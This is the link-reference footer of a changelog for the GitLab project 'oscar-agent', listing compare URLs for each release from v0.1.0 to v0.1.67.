[0.1.67]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.66...v0.1.67
[0.1.66]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.65...v0.1.66
[0.1.65]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.64...v0.1.65
[0.1.64]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.63...v0.1.64
[0.1.63]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.62...v0.1.63
[0.1.62]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.61...v0.1.62
[0.1.61]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.60...v0.1.61
[0.1.60]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.59...v0.1.60
[0.1.59]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.58...v0.1.59
[0.1.58]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.57...v0.1.58
[0.1.57]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.56...v0.1.57
[0.1.56]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.55...v0.1.56
[0.1.55]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.54...v0.1.55
[0.1.54]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.53...v0.1.54
[0.1.53]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.52...v0.1.53
[0.1.52]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.51...v0.1.52
[0.1.51]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.50...v0.1.51
[0.1.50]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.49...v0.1.50
[0.1.49]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.48...v0.1.49
[0.1.48]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.47...v0.1.48
[0.1.47]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.46...v0.1.47
[0.1.46]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.45...v0.1.46
[0.1.45]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.44...v0.1.45
[0.1.44]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.43...v0.1.44
[0.1.43]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.42...v0.1.43
[0.1.42]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.41...v0.1.42
[0.1.41]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.40...v0.1.41
[0.1.40]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.39...v0.1.40
[0.1.39]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.38...v0.1.39
[0.1.38]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.37...v0.1.38
[0.1.37]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.36...v0.1.37
[0.1.36]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.35...v0.1.36
[0.1.35]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.34...v0.1.35
[0.1.34]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.33...v0.1.34
[0.1.33]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.32...v0.1.33
[0.1.32]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.31...v0.1.32
[0.1.31]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.30...v0.1.31
[0.1.30]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.29...v0.1.30
[0.1.29]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.28...v0.1.29
[0.1.28]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.27...v0.1.28
[0.1.27]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.26...v0.1.27
[0.1.26]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.25...v0.1.26
[0.1.25]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.24...v0.1.25
[0.1.24]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.23...v0.1.24
[0.1.23]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.22...v0.1.23
[0.1.22]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.21...v0.1.22
[0.1.21]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.20...v0.1.21
[0.1.20]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.19...v0.1.20
[0.1.19]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.18...v0.1.19
[0.1.18]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.17...v0.1.18
[0.1.17]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.16...v0.1.17
[0.1.16]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.15...v0.1.16
[0.1.15]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.14...v0.1.15
[0.1.14]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.13...v0.1.14
[0.1.13]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.12...v0.1.13
[0.1.12]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.11...v0.1.12
[0.1.11]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.10...v0.1.11
[0.1.10]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.9...v0.1.10
[0.1.9]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.8...v0.1.9
[0.1.8]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.7...v0.1.8
[0.1.7]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.6...v0.1.7
[0.1.6]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.5...v0.1.6
[0.1.5]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.4...v0.1.5
[0.1.4]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.3...v0.1.4
[0.1.3]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.2...v0.1.3
[0.1.2]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.1...v0.1.2
[0.1.1]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.0...v0.1.1
[0.1.0]: https://gitlab.com/ArkHost/oscar-agent/-/releases/v0.1.0
